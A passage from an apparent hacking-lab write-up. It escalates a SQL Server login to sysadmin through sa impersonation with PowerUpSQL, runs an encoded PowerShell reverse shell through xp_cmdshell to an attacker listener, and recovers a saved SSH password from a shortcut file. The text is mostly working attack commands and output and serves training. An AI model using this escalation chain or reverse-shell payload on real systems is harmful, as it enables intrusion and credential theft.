Verbose: localhost : START VULNERABILITY CHECK: Excessive Privilege - Database Ownership Chaining
Verbose: localhost : CONNECTION SUCCESS.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Excessive Privilege - Database Ownership Chaining
Verbose: localhost : START VULNERABILITY CHECK: PERMISSION - CREATE PROCEDURE
Verbose: localhost : CONNECTION SUCCESS
Verbose: localhost : Grabbing permissions for the master database...
Verbose: localhost : Grabbing permissions for the tempdb database...
Verbose: localhost : Grabbing permissions for the msdb database...
Verbose: localhost : - The current login doesn't have the CREATE PROCEDURE permission in any databases.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: PERMISSION - CREATE PROCEDURE
Verbose: localhost : START VULNERABILITY CHECK: Excessive Privilege - xp_dirtree
Verbose: localhost : CONNECTION SUCCESS.
Verbose: localhost : - At least one principal has EXECUTE privileges on xp_dirtree.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Excessive Privilege - XP_DIRTREE
Verbose: localhost : START VULNERABILITY CHECK: Excessive Privilege - xp_fileexist
Verbose: localhost : CONNECTION SUCCESS.
Verbose: localhost : - The  principal has EXECUTE privileges on xp_fileexist.
Verbose: localhost : - You do not have Administrator rights. Run this function as an Administrator in order to load Inveigh.
Access denied 
At C:\Users\fred.green\PowerUpSQL.ps1:21311 char:44
+ ...     $AttackerIp = (Test-Connection -ComputerName 127.0.0.1 -Count 1 |
+                        ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : InvalidOperation: (:) [Test-Connection], ManagementException
    + FullyQualifiedErrorId : TestConnectionException,Microsoft.PowerShell.Commands.TestConnectionCommand
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Excessive Privilege - xp_fileexist
Verbose: localhost : START VULNERABILITY CHECK: DATABASE ROLE - DB_DDLAMDIN
Verbose: localhost : CONNECTION SUCCESS
Verbose: localhost : COMPLETED VULNERABILITY CHECK: DATABASE ROLE - DB_DDLADMIN
Verbose: localhost : START VULNERABILITY CHECK: DATABASE ROLE - DB_OWNER
Verbose: localhost : CONNECTION SUCCESS
Verbose: localhost : COMPLETED VULNERABILITY CHECK: DATABASE ROLE - DB_OWNER
Verbose: localhost : START VULNERABILITY CHECK: SEARCH DATA BY COLUMN
Verbose: localhost : CONNECTION SUCCESS
Verbose: localhost : - Searching for column names that match criteria...
Verbose: localhost : - No columns were found that matched the search.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: SEARCH DATA BY COLUMN
Verbose: localhost : START VULNERABILITY CHECK: Potential SQL Injection - EXECUTE AS OWNER
Verbose: localhost : Connection Success.
Verbose: localhost : Checking databases below for vulnerable stored procedures:
Verbose: localhost : - Checking master database...
Verbose: localhost : - 0 found in master database
Verbose: localhost : - Checking tempdb database...
Verbose: localhost : - 0 found in tempdb database
Verbose: localhost : - Checking msdb database...
Verbose: localhost : - 0 found in msdb database
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Potential SQL Injection - EXECUTE AS OWNER
Verbose: localhost : START VULNERABILITY CHECK: Potential SQL Injection - Signed by Certificate Login
Verbose: localhost : Connection Success.
Verbose: localhost : Checking databases below for vulnerable stored procedures:
Verbose: localhost : - Checking master database...
Verbose: localhost : - 0 found in master database
Verbose: localhost : - Checking tempdb database...
Verbose: localhost : - 0 found in tempdb database
Verbose: localhost : - Checking msdb database...
Verbose: localhost : - 0 found in msdb database
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Potential SQL Injection - Signed by Certificate Login
Verbose: localhost : START VULNERABILITY CHECK: Excessive Privilege - Auto Execute Stored Procedure
Verbose: localhost : Connection Success.
Verbose: localhost : Checking for autoexec stored procedures...
Verbose: localhost : No stored procedures were found configured to auto execute.
Verbose: localhost : COMPLETED VULNERABILITY CHECK.
Verbose: COMPLETED ALL VULNERABILITY CHECKS.


ComputerName  : localhost
Instance      : localhost
Vulnerability : Excessive Privilege - Impersonate Login
Description   : The current SQL Server login can impersonate other logins.  This may allow an authenticated login to gain additional privileges.
Remediation   : Consider using an alterative to impersonation such as signed stored procedures. Impersonation is enabled using a command like: GRANT IMPERSONATE ON Login::sa to [user]. It can be removed using a command like: REVOKE IMPERSONATE ON
                Login::sa to [user]
Severity      : High
IsVulnerable  : Yes
IsExploitable : Yes
Exploited     : No
ExploitCmd    : Invoke-SQLAuditPrivImpersonateLogin -Instance localhost -Exploit
Details       : WIN-0MTGMLVOBBO\fred.green can impersonate the sa SYSADMIN login. This test was ran with the WIN-0MTGMLVOBBO\fred.green login.
Reference     : https://msdn.microsoft.com/en-us/library/ms181362.aspx
Author        : Scott Sutherland (@_nullbind), NetSPI 2016

ComputerName  : localhost
Instance      : localhost
Vulnerability : Excessive Privilege - Execute xp_dirtree
Description   : xp_dirtree is a native extended stored procedure that can be executed by members of the Public role by default in SQL Server 2000-2014. Xp_dirtree can be used to force the SQL Server service account to authenticate to a remote
                attacker.  The service account password hash can then be captured + cracked or relayed to gain unauthorized access to systems. This also means xp_dirtree can be used to escalate a lower privileged user to sysadmin when a machine or
                managed account isnt being used.  Thats because the SQL Server service account is a member of the sysadmin role in SQL Server 2000-2014, by default.
Remediation   : Remove EXECUTE privileges on the XP_DIRTREE procedure for non administrative logins and roles.  Example command: REVOKE EXECUTE ON xp_dirtree to Public
Severity      : Medium
IsVulnerable  : Yes
IsExploitable : Yes
Exploited     : No
ExploitCmd    : Crack the password hash offline or relay it to another system.
Details       : The public principal has EXECUTE privileges on the xp_dirtree procedure in the master database.
Reference     : https://blog.netspi.com/executing-smb-relay-attacks-via-sql-server-using-metasploit/
Author        : Scott Sutherland (@_nullbind), NetSPI 2016

ComputerName  : localhost
Instance      : localhost
Vulnerability : Excessive Privilege - Execute xp_fileexist
Description   : xp_fileexist is a native extended stored procedure that can be executed by members of the Public role by default in SQL Server 2000-2014. Xp_dirtree can be used to force the SQL Server service account to authenticate to a remote
                attacker.  The service account password hash can then be captured + cracked or relayed to gain unauthorized access to systems. This also means xp_dirtree can be used to escalate a lower privileged user to sysadmin when a machine or
                managed account isnt being used.  Thats because the SQL Server service account is a member of the sysadmin role in SQL Server 2000-2014, by default.
Remediation   : Remove EXECUTE privileges on the xp_fileexist procedure for non administrative logins and roles.  Example command: REVOKE EXECUTE ON xp_fileexist to Public
Severity      : Medium
IsVulnerable  : Yes
IsExploitable : Yes
Exploited     : No
ExploitCmd    : Crack the password hash offline or relay it to another system.
Details       : The public principal has EXECUTE privileges on xp_fileexist procedure in the master database.
Reference     : https://blog.netspi.com/executing-smb-relay-attacks-via-sql-server-using-metasploit/
Author        : Scott Sutherland (@_nullbind), NetSPI 2016
```

<p class="mb-3">Notice that we load PowerUpSQL.ps1 directly into the memory by running <code>. .\PowerUpSQL.ps1</code>, then we ran <code>Invoke-SQLAudit -Instance localhost -Verbose</code>. In the output, we notice the following:</p>

```console
ComputerName  : localhost
Instance      : localhost
Vulnerability : Excessive Privilege - Impersonate Login
Description   : The current SQL Server login can impersonate other logins.  This may allow an authenticated login to gain additional privileges.
Remediation   : Consider using an alterative to impersonation such as signed stored procedures. Impersonation is enabled using a command like: GRANT IMPERSONATE ON Login::sa to [user]. It can be removed using a command like: REVOKE IMPERSONATE ON
                Login::sa to [user]
Severity      : High
IsVulnerable  : Yes
IsExploitable : Yes
Exploited     : No
ExploitCmd    : Invoke-SQLAuditPrivImpersonateLogin -Instance localhost -Exploit
Details       : WIN-0MTGMLVOBBO\fred.green can impersonate the sa SYSADMIN login. This test was ran with the WIN-0MTGMLVOBBO\fred.green login.
Reference     : https://msdn.microsoft.com/en-us/library/ms181362.aspx
Author        : Scott Sutherland (@_nullbind), NetSPI 2016
```

<p class="mb-3"><code>fred.green</code> has <code>IMPERSONATE</code> permission on the <code>sa</code> (sysadmin) account. In SQL Server, when login A is granted <code>IMPERSONATE</code> on login B, A can execute queries in B's security context without knowing B's credentials, effectively becoming B for that session. Since <code>sa</code> holds sysadmin, any login that can impersonate <code>sa</code> inherits sysadmin privileges, resulting in full privilege escalation from <code>fred.green</code> to sysadmin.</p>

```console
*Evil-WinRM* PS C:\Users\fred.green> Invoke-SQLEscalatePriv -Instance localhost -Verbose
Verbose: localhost : Checking if you're already a sysadmin...
Verbose: localhost : You're not a sysadmin, attempting to change that...
Verbose: LOADING VULNERABILITY CHECKS.
Verbose: RUNNING VULNERABILITY CHECKS.
Verbose: localhost : RUNNING VULNERABILITY CHECKS...
Verbose: localhost : START VULNERABILITY CHECK: Default SQL Server Login Password
Verbose: localhost : No named instance found.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Default SQL Server Login Password
Verbose: localhost : START VULNERABILITY CHECK: Weak Login Password
Verbose: localhost : CONNECTION SUCCESS.
Verbose: localhost - Getting supplied login...
Verbose: localhost : Enumerating principal names from 10000 principal IDs..
Verbose: localhost - Performing dictionary attack...
Verbose: localhost - Failed Login: User = sa Password = sa
Verbose: localhost - Failed Login: User = ##MS_SQLResourceSigningCertificate## Password = ##MS_SQLResourceSigningCertificate##
Verbose: localhost - Failed Login: User = ##MS_SQLReplicationSigningCertificate## Password = ##MS_SQLReplicationSigningCertificate##
Verbose: localhost - Failed Login: User = ##MS_SQLAuthenticatorCertificate## Password = ##MS_SQLAuthenticatorCertificate##
Verbose: localhost - Failed Login: User = ##MS_PolicySigningCertificate## Password = ##MS_PolicySigningCertificate##
Verbose: localhost - Failed Login: User = ##MS_SmoExtendedSigningCertificate## Password = ##MS_SmoExtendedSigningCertificate##
Verbose: localhost - Failed Login: User = ##MS_PolicyEventProcessingLogin## Password = ##MS_PolicyEventProcessingLogin##
Verbose: localhost - Failed Login: User = ##MS_PolicyTsqlExecutionLogin## Password = ##MS_PolicyTsqlExecutionLogin##
Verbose: localhost - Failed Login: User = ##MS_AgentSigningCertificate## Password = ##MS_AgentSigningCertificate##
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Weak Login Password
Verbose: localhost : START VULNERABILITY CHECK: PERMISSION - IMPERSONATE LOGIN
Verbose: localhost : CONNECTION SUCCESS.
Verbose: localhost : - Logins can be impersonated.
Verbose: localhost : - WIN-0MTGMLVOBBO\fred.green can impersonate the sa sysadmin login.
Verbose: localhost : - EXPLOITING: Starting exploit process...
Verbose: localhost : - EXPLOITING: Verified that the current user (WIN-0MTGMLVOBBO\fred.green) is NOT a sysadmin.
Verbose: localhost : - EXPLOITING: Attempting to add the current user (WIN-0MTGMLVOBBO\fred.green) to the sysadmin role by impersonating sa...
Verbose: localhost : - EXPLOITING: It was possible to make the current user (WIN-0MTGMLVOBBO\fred.green) a sysadmin!
Verbose: localhost : COMPLETED VULNERABILITY CHECK: PERMISSION - IMPERSONATE LOGIN
Verbose: localhost : START VULNERABILITY CHECK: Excessive Privilege - Server Link
Verbose: localhost : CONNECTION SUCCESS.
Verbose: localhost : - No exploitable SQL Server links were found.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Excessive Privilege - Server Link
Verbose: localhost : START VULNERABILITY CHECK: Excessive Privilege - Trusted Database
Verbose: localhost : CONNECTION SUCCESS.
Verbose: localhost : - No non-default trusted databases were found.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Excessive Privilege - Trusted Database
Verbose: localhost : START VULNERABILITY CHECK: Excessive Privilege - Database Ownership Chaining
Verbose: localhost : CONNECTION SUCCESS.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Excessive Privilege - Database Ownership Chaining
Verbose: localhost : START VULNERABILITY CHECK: PERMISSION - CREATE PROCEDURE
Verbose: localhost : CONNECTION SUCCESS
Verbose: localhost : Grabbing permissions for the master database...
Verbose: localhost : Grabbing permissions for the tempdb database...
Verbose: localhost : Grabbing permissions for the model database...
Verbose: localhost : Grabbing permissions for the msdb database...
Verbose: localhost : - The current login doesn't have the CREATE PROCEDURE permission in any databases.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: PERMISSION - CREATE PROCEDURE
Verbose: localhost : START VULNERABILITY CHECK: Excessive Privilege - xp_dirtree
Verbose: localhost : CONNECTION SUCCESS.
Verbose: localhost : - At least one principal has EXECUTE privileges on xp_dirtree.
Verbose: localhost : - You do not have Administrator rights. Run this function as an Administrator in order to load Inveigh.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Excessive Privilege - XP_DIRTREE
Verbose: localhost : START VULNERABILITY CHECK: Excessive Privilege - xp_fileexist
Verbose: localhost : CONNECTION SUCCESS.
Verbose: localhost : - The  principal has EXECUTE privileges on xp_fileexist.
Verbose: localhost : - You do not have Administrator rights. Run this function as an Administrator in order to load Inveigh.
Access denied 
At C:\Users\fred.green\PowerUpSQL.ps1:21311 char:44
+ ...     $AttackerIp = (Test-Connection -ComputerName 127.0.0.1 -Count 1 |
+                        ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : InvalidOperation: (:) [Test-Connection], ManagementException
    + FullyQualifiedErrorId : TestConnectionException,Microsoft.PowerShell.Commands.TestConnectionCommand
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Excessive Privilege - xp_fileexist
Verbose: localhost : START VULNERABILITY CHECK: DATABASE ROLE - DB_DDLAMDIN
Verbose: localhost : CONNECTION SUCCESS
Verbose: localhost : COMPLETED VULNERABILITY CHECK: DATABASE ROLE - DB_DDLADMIN
Verbose: localhost : START VULNERABILITY CHECK: DATABASE ROLE - DB_OWNER
Verbose: localhost : CONNECTION SUCCESS
Verbose: localhost : COMPLETED VULNERABILITY CHECK: DATABASE ROLE - DB_OWNER
Verbose: localhost : START VULNERABILITY CHECK: SEARCH DATA BY COLUMN
Verbose: localhost : CONNECTION SUCCESS
Verbose: localhost : - Searching for column names that match criteria...
Verbose: localhost : - No columns were found that matched the search.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: SEARCH DATA BY COLUMN
Verbose: localhost : START VULNERABILITY CHECK: Potential SQL Injection - EXECUTE AS OWNER
Verbose: localhost : Connection Success.
Verbose: localhost : Checking databases below for vulnerable stored procedures:
Verbose: localhost : - Checking master database...
Verbose: localhost : - 0 found in master database
Verbose: localhost : - Checking tempdb database...
Verbose: localhost : - 0 found in tempdb database
Verbose: localhost : - Checking model database...
Verbose: localhost : - 0 found in model database
Verbose: localhost : - Checking msdb database...
Verbose: localhost : - 0 found in msdb database
Verbose: localhost : No automatic exploitation option has been provided. Uninformed exploitation of SQLi can have a negative impact on production environments.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Potential SQL Injection - EXECUTE AS OWNER
Verbose: localhost : START VULNERABILITY CHECK: Potential SQL Injection - Signed by Certificate Login
Verbose: localhost : Connection Success.
Verbose: localhost : Checking databases below for vulnerable stored procedures:
Verbose: localhost : - Checking master database...
Verbose: localhost : - 0 found in master database
Verbose: localhost : - Checking tempdb database...
Verbose: localhost : - 0 found in tempdb database
Verbose: localhost : - Checking model database...
Verbose: localhost : - 0 found in model database
Verbose: localhost : - Checking msdb database...
Verbose: localhost : - 0 found in msdb database
Verbose: localhost : No automatic exploitation option has been provided. Uninformed exploitation of SQLi can have a negative impact on production environments.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Potential SQL Injection - Signed by Certificate Login
Verbose: localhost : START VULNERABILITY CHECK: Excessive Privilege - Auto Execute Stored Procedure
Verbose: localhost : Connection Success.
Verbose: localhost : Checking for autoexec stored procedures...
Verbose: localhost : No stored procedures were found configured to auto execute.
Verbose: localhost : COMPLETED VULNERABILITY CHECK.
Verbose: COMPLETED ALL VULNERABILITY CHECKS.
Verbose: localhost : Success! You are now a sysadmin!
```

<p class="mb-3">To escalate <code>fred.green</code>'s privileges, we ran <code>Invoke-SQLEscalatePriv -Instance localhost -Verbose</code>. We then verify with <code>Get-SQLServerInfo -Instance localhost</code>.</p>

```console
*Evil-WinRM* PS C:\Users\fred.green> Get-SQLServerInfo -Instance localhost


ComputerName           : localhost
Instance               : WIN-0MTGMLVOBBO\SQLEXPRESS
DomainName             : WORKGROUP
ServiceProcessID       : 3988
ServiceName            : MSSQL$SQLEXPRESS
ServiceAccount         : .\sysadmin
AuthenticationMode     : Windows Authentication
ForcedEncryption       : 0
Clustered              : No
SQLServerVersionNumber : 17.0.1000.7
SQLServerMajorVersion  : 2025
SQLServerEdition       : Express Edition (64-bit)
SQLServerServicePack   : RTM
OSArchitecture         : X64
OsMachineType          : ServerNT
OSVersionName          : Windows Server 2022 Standard Evaluation
OsVersionNumber        : SQL
Currentlogin           : WIN-0MTGMLVOBBO\fred.green
IsSysadmin             : Yes
ActiveSessions         : 1
```

<p class="mb-3">The next step is to run a reverse shell so that we can run commands as <code>sysadmin</code>, since we do not have the <code>sysadmin</code>'s password to login directly as that account. We can utilize PowerUpSQL.ps1 to run OS commands through <code>xp_cmdshell</code>, as shown in the example below:</p>

```console
*Evil-WinRM* PS C:\Users\fred.green> Invoke-SQLOSCmd -Instance localhost -Command "whoami" -Verbose
Verbose: Creating runspace pool and session states
Verbose: localhost : Connection Success.
Verbose: localhost : You are a sysadmin.
Verbose: localhost : Show Advanced Options is disabled.
Verbose: localhost : Enabled Show Advanced Options.
Verbose: localhost : xp_cmdshell is disabled.
Verbose: localhost : Enabled xp_cmdshell.
Verbose: localhost : Running command: whoami
Verbose: localhost : Disabling xp_cmdshell
Verbose: localhost : Disabling Show Advanced Options
Verbose: Closing the runspace pool

ComputerName Instance  CommandResults
------------ --------  --------------
localhost    localhost win-0mtgmlvobbo\sysadmin
```

<p class="mb-3">We use revshells.com to generate our PowerShell Base64 reverse shell that connects to our attacker machine's IP address and port, and copy the generated command.</p>

```console
*Evil-WinRM* PS C:\Users\fred.green> $cmd = "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMgAwADAALgAxADMANgAuADIAMwAiACwANAA0ADQANAApADsAJABzAHQAcgBlAGEAbQAgAD0AIAAkAGMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsAWwBiAHkAdABlAFsAXQBdACQAYgB5AHQAZQBzACAAPQAgADAALgAuADYANQA1ADMANQB8ACUAewAwAH0AOwB3AGgAaQBsAGUAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsAOwAkAGQAYQB0AGEAIAA9ACAAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAALQBUAHkAcABlAE4AYQBtAGUAIABTAHkAcwB0AGUAbQAuAFQAZQB4AHQALgBBAFMAQwBJAEkARQBuAGMAbwBkAGkAbgBnACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgB5AHQAZQBzACwAMAAsACAAJABpACkAOwAkAHMAZQBuAGQAYgBhAGMAawAgAD0AIAAoAGkAZQB4ACAAJABkAGEAdABhACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACAAKQA7ACQAcwBlAG4AZABiAGEAYwBrADIAIAA9ACAAJABzAGUAbgBkAGIAYQBjAGsAIAArACAAIgBQAFMAIAAiACAAKwAgACgAcAB3AGQAKQAuAFAAYQB0AGgAIAArACAAIgA+ACAAIgA7ACQAcwBlAG4AZABiAHkAdABlACAAPQAgACgAWwB0AGUAeAB0AC4AZQBuAGMAbwBkAGkAbgBnAF0AOgA6AEEAUwBDAEkASQApAC4ARwBlAHQAQgB5AHQAZQBzACgAJABzAGUAbgBkAGIAYQBjAGsAMgApADsAJABzAHQAcgBlAGEAbQAuAFcAcgBpAHQAZQAoACQAcwBlAG4AZABiAHkAdABlACwAMAAsACQAcwBlAG4AZABiAHkAdABlAC4ATABlAG4AZwB0AGgAKQA7ACQAcwB0AHIAZQBhAG0ALgBGAGwAdQBzAGgAKAApAH0AOwAkAGMAbABpAGUAbgB0AC4AQwBsAG8AcwBlACgAKQA="
*Evil-WinRM* PS C:\Users\fred.green> Invoke-SQLOSCmd -Instance localhost -Command $cmd -Verbose
Verbose: Creating runspace pool and session states
Verbose: localhost : Connection Success.
Verbose: localhost : You are a sysadmin.
Verbose: localhost : Show Advanced Options is disabled.
Verbose: localhost : Enabled Show Advanced Options.
Verbose: localhost : xp_cmdshell is disabled.
Verbose: localhost : Enabled xp_cmdshell.
Verbose: localhost : Running command: powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMgAwADAALgAxADMANgAuADIAMwAiACwANAA0ADQANAApADsAJABzAHQAcgBlAGEAbQAgAD0AIAAkAGMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsAWwBiAHkAdABlAFsAXQBdACQAYgB5AHQAZQBzACAAPQAgADAALgAuADYANQA1ADMANQB8ACUAewAwAH0AOwB3AGgAaQBsAGUAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsAOwAkAGQAYQB0AGEAIAA9ACAAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAALQBUAHkAcABlAE4AYQBtAGUAIABTAHkAcwB0AGUAbQAuAFQAZQB4AHQALgBBAFMAQwBJAEkARQBuAGMAbwBkAGkAbgBnACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgB5AHQAZQBzACwAMAAsACAAJABpACkAOwAkAHMAZQBuAGQAYgBhAGMAawAgAD0AIAAoAGkAZQB4ACAAJABkAGEAdABhACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACAAKQA7ACQAcwBlAG4AZABiAGEAYwBrADIAIAA9ACAAJABzAGUAbgBkAGIAYQBjAGsAIAArACAAIgBQAFMAIAAiACAAKwAgACgAcAB3AGQAKQAuAFAAYQB0AGgAIAArACAAIgA+ACAAIgA7ACQAcwBlAG4AZABiAHkAdABlACAAPQAgACgAWwB0AGUAeAB0AC4AZQBuAGMAbwBkAGkAbgBnAF0AOgA6AEEAUwBDAEkASQApAC4ARwBlAHQAQgB5AHQAZQBzACgAJABzAGUAbgBkAGIAYQBjAGsAMgApADsAJABzAHQAcgBlAGEAbQAuAFcAcgBpAHQAZQAoACQAcwBlAG4AZABiAHkAdABlACwAMAAsACQAcwBlAG4AZABiAHkAdABlAC4ATABlAG4AZwB0AGgAKQA7ACQAcwB0AHIAZQBhAG0ALgBGAGwAdQBzAGgAKAApAH0AOwAkAGMAbABpAGUAbgB0AC4AQwBsAG8AcwBlACgAKQA=
Verbose: Closing the runspace pool
```

<p class="mb-3">On our attacker machine, run <code>nc -lvnp 4444</code> in a separate terminal to prepare to catch the incoming reverse shell connection. Then we run the <code>Invoke-SQLOSCmd -Instance localhost -Command $cmd -Verbose</code> to execute the reverse shell. Once we have an active reverse shell connection, we navigate to the <code>C:\Users\sysadmin.WIN-0MTGMLVOBBO</code> folder.</p>

```console
PS C:\Windows\system32> cd C:\Users
PS C:\Users> dir


    Directory: C:\Users


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
d-----         5/22/2026   7:52 AM                Administrator                                                        
d-----         12/8/2026   5:27 PM                fred.green                                                           
d-r---         5/21/2026   9:15 AM                Public                                                               
d-----         5/22/2026   8:27 AM                sysadmin.WIN-0MTGMLVOBBO                                             


PS C:\Users> cd sysadmin.WIN-0MTGMLVOBBO
PS C:\Users\sysadmin.WIN-0MTGMLVOBBO> tree /f
Folder PATH listing
Volume serial number is 9CE5-D8BE
C:.
+---Desktop
+---Documents
?       ssh.lnk
?       
+---Downloads
+---Favorites
+---Links
+---Music
+---Pictures
+---Saved Games
+---Videos
PS C:\Users\sysadmin.WIN-0MTGMLVOBBO> cd Documents
PS C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents> dir


    Directory: C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
-a----         5/22/2026   9:32 AM           1500 ssh.lnk                                                              


PS C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents> $sh = New-Object -ComObject WScript.Shell
PS C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents> $lnk = $sh.CreateShortcut('C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents\ssh.lnk')
PS C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents> $lnk.TargetPath
C:\Windows\System32\OpenSSH\ssh.exe
PS C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents> $lnk.Arguments
admin@10.0.0.1 -p RRxcgEJSpZPnQAR90
```

<p class="mb-3">Recursively listing all folder contents reveal a <code>ssh.lnk</code> inside the Documents folder. We read a <code>.lnk</code> (Windows shortcut) file to recover possible saved credentials. Inspecting its properties reveals a possible password <code>RRxcgEJSpZPnQAR90</code>. We then test the validity of the credentials <code>sysadmin</code>:<code>RRxcgEJSpZPnQAR90</code> using Netexec.</p>

```console
user@debian:~/newhire$ nxc smb 10.1.245.146 -u sysadmin -p 'RRxcgEJSpZPnQAR90'
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\sysadmin:RRxcgEJSpZPnQAR90 
```

<p class="mb-3">The password turns out to be valid.</p>
<p class="mb-5"><strong>Answer:</strong> RRxcgEJSpZPnQAR90</p>
<br />




<hr />
<section class="text-center" style="margin-top:1.5rem; margin-bottom:1.5rem;">
<p class="mb-1" style="font-style:italic; font-size:1.125rem;">See you in the next Hacking Lab.</p>
<p class="mb-0" style="font-weight:700;">@aaronamran</p>
<p class="text-muted small mt-1">December 2026</p>
</section>

<div class="writeup-nav">
</div>
</div>